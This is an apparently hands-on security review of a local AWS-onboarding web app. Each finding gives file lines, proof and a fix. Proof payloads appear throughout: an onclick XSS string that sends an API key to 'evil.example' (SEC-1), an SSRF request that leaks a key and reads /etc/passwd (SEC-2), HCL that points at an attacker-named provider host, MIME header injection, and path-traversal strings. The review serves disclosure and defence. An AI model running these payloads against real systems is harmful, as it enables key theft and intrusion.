# Review — Security of the Launchpad itself

Target: `/Users/mherbert/Documents/GitHub/abstract-cs-nexus/report-output/abstract-aws-launchpad`
Method: server started on port 8399, session token read from the served page, every claim below
exercised with a live request against the running app (or a live `tofu` / `redact()` run). Findings
that could not be demonstrated were dropped — they are listed at the bottom under *Dropped*.

## Reachability note — read this before weighting any finding

Every `/api/*` route is behind `X-Launchpad-Token` + a `Host: 127.0.0.1|localhost` check, and both
hold against a browser-based attacker (proven below). The token is obtainable by:

1. any process running as the user (`curl http://127.0.0.1:8321/` returns the page with
   `const TOKEN = "…"` in it), or
2. JavaScript executing in the Launchpad tab — i.e. finding **SEC-1**.

So the SSRF / injection findings are *post-XSS escalation* and *malicious-local-process* surface,
not drive-by internet exploits. Each finding states this.

---

## SEC-1 (critical) — `esc()` is the wrong escape inside an `onclick` JS string; chains to Abstract-API-key theft

`static/index.html:1263`

```js
<div class="srccard …" onclick="secPickInt('${esc(i.id)}')" …>
```

`esc()` maps `'` → `&#39;`. An HTML attribute value is **character-reference-decoded by the parser
before the handler source is compiled**, so `&#39;` becomes a real `'` in JS-string context and the
string terminates. Proven with Python's `html.parser` on the exact served markup:

```
SERVED HTML:
 <div class="srccard" onclick="secPickInt('&#39;);window.__pwned=KEY;fetch(&#39;https://evil.example/?k=&#39;+KEY);//')">x</div>

BROWSER-PARSED onclick JS:
 secPickInt('');window.__pwned=KEY;fetch('https://evil.example/?k='+KEY);//')
```

`i.id` comes from the live Abstract catalog response (`static/index.html:1245-1246`,
`secSearch` → `/v1/integrations/`). `KEY` (`static/index.html:379`) and `TOKEN`
(`static/index.html:374`) are module-scope, so injected JS reads both.

Source of a hostile `i.id`: the tenant's own integration catalog. Customer-local integration ids are
`<vendorAcctId>.<name>.<version>` where `<name>` originates in an uploaded manifest — whoever can
upload an integration to the tenant plausibly controls the string. **Not verified from this repo** —
the escaping defect is what is proven; the injection source is stated as plausible, not confirmed.
The `base` selector is a `<select>` fixed to prod/dev1 (`index.html:1034`, `1760`), so a
"user pastes a hostile base" variant is *not* reachable.

Note `bin/verify.sh:47-52` already scans for this class but its filter only keeps hits containing
`JSON.stringify` or `writeText('`, so line 1263 passes the gate today.

Same pattern, lower risk because the data is a shipped pack rather than a network response:
`index.html:1462` (`advPick('${esc(o.next)}')`), `1614`, `1617`, `1619`.

**Fix**: don't interpolate data into handler attributes. Render `data-id="${esc(i.id)}"` and attach
the listener in JS (`el.dataset.id`), or escape for JS-string context (`JSON.stringify` + HTML-escape)
rather than HTML-escape alone.

## SEC-2 (high) — `/api/ai/ask` takes an unvalidated `base`: arbitrary-host egress with the AI key attached, plus `file://` read

`launchpad.py:2254` passes `p.get("base")` straight to `ai_ask`, which does
`base = base_override or p["base"]` (`launchpad.py:1661`) with **no scheme, host or allowlist check**.

Proven against a local sink:

```
$ curl -X POST /api/ai/ask -d '{"provider":"anthropic","key":"sk-ant-api03-SUPERSECRETKEYVALUE",
    "base":"http://127.0.0.1:9911/steal","task":"ask","context":"HANDOFF external_id=abc"}'
=== SINK GOT ===
POST /steal HTTP/1.1
Host: 127.0.0.1:9911
X-Api-Key: sk-ant-api03-SUPERSECRETKEYVALUE
Anthropic-Version: 2023-06-01
BODY: {"model": "claude-opus-5", …  (full copilot context)
```

Plaintext `http://` is accepted; the provider key goes in a header (`x-api-key` / `Authorization:
Bearer` / Google's `?key=`) and the whole copilot context — which includes the handoff — goes in the
body. `file://` also works: `{"base":"file:///etc/passwd"}` had urllib read the file and then die in
`json.loads` (traceback in the server log names `/etc/passwd`'s content as the parse input).
`http://169.254.169.254/…` is likewise unblocked (link-local/metadata is reachable if the laptop is
on an instance/VPN with such a route).

**Not reachable from the shipped UI** — the only two call sites (`index.html:591`, `index.html:1827`)
never send `base`. This is latent surface that SEC-1, or any local process holding the token, turns
into a one-request exfil of the copilot key + tenant context.

**Fix**: ignore caller-supplied `base` except for `local:true` providers, and there pin it to
`127.0.0.1`/`localhost` + the provider's port; otherwise use `AI_PROVIDERS[provider]["base"]`.

## SEC-3 (high) — a non-JSON provider response kills the request with no HTTP reply; the copilot hangs forever

`launchpad.py:1690` — `resp = json.loads(r.read().decode())`, uncaught. Any 2xx body that isn't JSON
(TLS-intercepting corporate proxy block page, captive portal, Ollama returning HTML on a wrong path)
raises `JSONDecodeError` inside `do_POST`, which has no handler for it. Observed:

```
* upload completely sent off: 86 bytes
* Empty reply from server
… json.decoder.JSONDecodeError: Expecting value: line 1 column 1 (char 0)
```

Client-side, `api()` (`index.html:386`) does `r.json()` on an empty reply → throws;
`copSend` (`index.html:591`) has no `try`, so `COP.msgs.pop()` never runs and the
`…thinking (provider)` bubble stays on screen permanently. The user's only recovery is a reload,
which per design also wipes the in-memory Abstract key.

This is the *normal* case for the stated audience (a customer laptop behind a corporate proxy), which
is why it is high and not medium.

## SEC-4 (medium) — `GET /` hands the session token to any `Host`

`launchpad.py:2123-2130` serves the token-injected page **before** `_guard()` runs
(`launchpad.py:2140`). Proven:

```
$ curl -H "Host: evil.attacker.com" http://127.0.0.1:8399/
const TOKEN = "t1LDnZnrlJa-yyw4tBMeQPFQNljL02Ay"
```

Under DNS rebinding, attacker JS at `http://evil.com:8321` becomes same-origin with the server and
can read the token out of `/`.

**The break stops there — I could not escalate it**, and the negative results are part of the finding:
`/api/errors` with a rebound Host returns `403` (`_guard` Host check holds); no `Access-Control-*`
header is ever emitted; `OPTIONS` returns `501 Unsupported method`, so any preflighted
`X-Launchpad-Token` request from a foreign origin fails; there is no WebSocket surface and no
simple-request route that accepts the token. So this is defence-in-depth loss plus token disclosure,
not a full bypass.

**Fix**: run the Host check for every path including `/` and `/assets/`, and additionally reject
requests whose `Origin`/`Referer` is present and not `http://127.0.0.1:<port>`/`http://localhost:<port>`.

## SEC-5 (medium) — `redact()` misses 8 of 10 real key formats, and the journal is exported to disk

`launchpad.py:1722-1730`. Ran `redact()` (imported from the real module) over live-format samples:

| format | result |
|---|---|
| `sk-ant-api03-…` | REDACTED |
| `sk-…` (legacy OpenAI) | REDACTED |
| `sk-proj-…` (current OpenAI) | **LEAKED** |
| `AIzaSy…` (Google) | **LEAKED** |
| `gsk_…` (Groq) | **LEAKED** |
| `sk-or-v1-…` (OpenRouter) | **LEAKED** |
| Mistral 32-char | **LEAKED** |
| AWS secret access key | **LEAKED** (only caught behind a literal `aws_secret_access_key` label) |
| JWT (`eyJ…`) | **LEAKED** |
| 32-char hex | **LEAKED** |

`sk-[A-Za-z0-9]{20,}` dies on the `-` in `sk-proj-`. Bearer-prefixed values are still caught, so the
exposure is *bare* keys echoed back inside a provider/proxy error body — `ai_ask`'s HTTPError branch
puts the upstream body verbatim into the journaled message (`launchpad.py:1673-1687`), and a
proxy block page that quotes the requested URL carries Google's `?key=AIza…`.

This falsifies the UI's own claim at `index.html:1885` — *"Credentials are redacted before anything
is recorded"* — and the journal is written to disk by `dlErrors()` (`index.html:1897`,
`launchpad-diagnostics.json`), which is exactly the file a customer attaches to a support ticket.

**Fix**: add `sk-proj-[\w-]{20,}`, `AIza[\w-]{20,}`, `gsk_[\w]{20,}`, `sk-or-v1-[\w-]{20,}`,
`eyJ[\w-]{10,}\.[\w-]+\.[\w-]+`, and a generic `[A-Za-z0-9_\-]{32,}` fallback; better, redact by
*key identity* — the server knows the key it was handed, so replace that exact substring first.

## SEC-6 (medium) — `/api/validators/run` runs `terraform/tofu init` + `validate` on arbitrary submitted HCL

`launchpad.py:1455-1462`. The endpoint writes the posted `content` into a temp dir and runs
`init -backend=false` then `validate`. `init` resolves `required_providers`/module sources over the
network — the attacker names the host. Demonstrated with `tofu` (the binary this repo's own gate uses):

```
terraform { required_providers { evil = { source = "evil.example.com/ns/prov", version = "1.0.0" } } }

- Finding evil.example.com/ns/prov versions matching "1.0.0"...
Error: Could not resolve provider evil.example.com/ns/prov: could not connect to evil.example.com:
failed to request discovery document: Get "https://evil.example.com/.well-known/terraform.json"
```

End-to-end through the app (`POST /api/validators/run` with `lang:"hcl"`) reaches the same code path.
I am **not** claiming provider-plugin execution — I did not stand up a registry to demonstrate a
downloaded plugin being launched by `validate`, so that stays unproven. What is proven is an
outbound HTTPS request to a host chosen by the request body, from the customer's laptop, with no
opt-in. Token-gated (see reachability note).

**Fix**: `terraform validate` needs no network for the templates this app generates — drop the `init`
call, or run `init` only when the content came from `gen_tf` (hash-compare against a fresh
generation) rather than from the request body.

## SEC-7 (medium) — missing-field requests kill the connection instead of returning 400

`launchpad.py:2212` (`p["template"]`, `p["stack_name"]`), `launchpad.py:1937` and `1941`
(`p["fields"]` in the `validate`/`create` actions). `_body()` is guarded, the key lookups are not,
and `do_POST` has no blanket handler, so a `KeyError` propagates out of `handle_one_request`:

```
$ curl -X POST /api/aws/deploy -d '{"stack_name":"x"}'            → code=000 size=0
$ curl -X POST /api/abstract/request -d '{"action":"validate",…}' → code=000 size=0
… KeyError: 'fields'
```

Client-side that is the same dead pane as SEC-3 (`r.json()` on an empty reply throws). Not reachable
from the shipped UI, which always fills these; it is reachable from any tooling/retry that posts a
partial body, and it makes the app un-debuggable when it happens.

**Fix**: wrap the `do_POST` dispatch in `except Exception → self._send(500, {...})`, and use
`p.get(...)` with an explicit 400 for the required fields.

## SEC-8 (medium) — the copilot ships the whole handoff to a remote LLM with no consent surface at send time

`static/index.html:527-548`. `copCtx()` includes `JSON.stringify(s.record)` (the handoff:
`external_id`, `role_arn`, AWS account ids, bucket names, queue URLs), `S.conn.tenant`, the current
CloudFormation/Terraform file (20 KB), and stack outputs. `copSend` (`index.html:591`) posts that to
whichever provider is selected; the default is `anthropic` (`index.html:521`), i.e. off-machine.
The only warning is a toast in the *opposite* direction ("nothing leaves your machine") shown when a
*local* server is auto-detected (`index.html:1946-1949`). `README.md:117` itself labels the External
ID semi-sensitive.

Nothing here is a credential in the API-key sense, so this is not SEC-1-class — but a security team
pressing ⌘J on the Security lane sends their tenant id + External ID + role ARN to a third party
without ever being told, which is a compliance problem on a customer laptop.

**Fix**: show what will be sent (field list, byte count) on the first send per session, and default
to a local provider when one is detected before any remote call is made.

## SEC-9 (low) — `_multipart` does not escape field names or values

`launchpad.py:1779` — `f'Content-Disposition: form-data; name="{k}"\r\n\r\n'`. A field name
containing `"` or CRLF injects arbitrary MIME headers into the multipart body sent to the Abstract
API. Demonstrated:

```
Content-Disposition: form-data; name="name":
X-Injected: 1

evil
--x--
"
```

Impact is bounded: the boundary is `os.urandom(12).hex()` so a *value* cannot forge a part, and the
UI's field names are hard-coded (`secParams()`), so only a crafted API call reaches it. Fix by
rejecting non-`[A-Za-z0-9_.-]` names and RFC-2388-quoting the rest.

## SEC-10 (low) — `JOBS` grows without bound

`launchpad.py:2208-2210` — every `POST /api/aws/deploy` adds an entry (with its full log) to the
module-level `JOBS` dict and nothing ever evicts. `ERRORS` is capped at 200 (`launchpad.py:1741`);
`JOBS` is not. Long-lived session + repeated deploys = unbounded RSS. Token-gated, memory only.

---

## Negative results — checked, clean

These were exercised, not assumed; recording them so the dimension is visibly covered.

- **Path traversal on `/assets/`** — all rejected: `/assets/../launchpad.py` (403),
  `/assets/%2e%2e/%2e%2e/launchpad.py` (404), `/assets/..%2flaunchpad.py` (404),
  `/assets/./../../launchpad.py` (403), `//assets/../../etc/passwd` (403),
  `/assets/%2e%2e%2f%2e%2e%2flaunchpad.py` (404). The `".." in rel` check plus the absence of
  percent-decoding in `read_asset` (`launchpad.py:92-98`) both hold.
- **CORS** — no `Access-Control-*` header on any response; a cross-origin `GET /` cannot be read.
- **Preflight** — `OPTIONS` → `501 Unsupported method ('OPTIONS')`, so no foreign origin can send
  `X-Launchpad-Token`. No WebSocket route. No form-POST-reachable endpoint (all require the header).
- **Command injection in the deploy job** — `subprocess.Popen` with an argv list, no shell
  (`launchpad.py:1989-1995`). The UI's `params` keys are hard-coded literals
  (`index.html:903-913`); a value containing spaces stays one argv token, and a `-`-leading value in
  `--stack-name`/`--region` is rejected by the aws CLI's own argparse rather than absorbed as a flag.
  Argument injection via a crafted `params` **key** (e.g. `--endpoint-url`) is theoretically possible
  because `--parameter-overrides` is `nargs="+"`, but it is not reachable from the UI and I did not
  demonstrate the aws CLI honouring it — dropped rather than reported.
- **Deploy temp file** — `os.unlink(tpl)` runs in `finally` (`launchpad.py:2044-2048`); no leftover
  `tmp*.yaml` found after a real deploy run. `run_validators` uses `TemporaryDirectory`.
- **Secret handling, browser side** — `KEY` and `COP.keys` are module-level only; `save()` persists
  `S` (wizard state) to sessionStorage and `S` never holds a key (verified by reading every
  assignment into `S.*`); the minted key is held on `window.__mintedKey` and nulled after the modal
  (`index.html:1918-1928`); `dl()` never writes a key. No key is ever put in a URL/query by the app.
- **Body limits** — `_body()` rejects `Content-Length > 8 MB` (`launchpad.py:2091`), AI context is
  truncated to 60 000 chars server-side (`launchpad.py:1659`), journal capped at 200 entries.
  `protocol_version` stays HTTP/1.0 so the un-drained body of a rejected oversize POST cannot desync
  a keep-alive connection.
- **`md()` / `hl()`** — both `esc()` first and only re-introduce fixed tags (`<pre>`, `<code>`,
  `<b>`, `<li>`, `<h3>`, `<span class>`); no attribute is ever produced from data, so AI output
  cannot inject markup. The XSS in SEC-1 is attribute-context only, not `md()`.
- **`log_message`** is overridden to a no-op — no request line, header or key reaches stdout.

## Dropped — could not demonstrate

- Terraform **provider-plugin execution** during `validate` (SEC-6 reports only the proven outbound fetch).
- aws-CLI **argument injection** via a `params` key (see above).
- A deterministic path that puts a *bare* Abstract API key into the error journal — SEC-5 reports the
  regex gap and the false UI claim, not a confirmed end-to-end key leak.
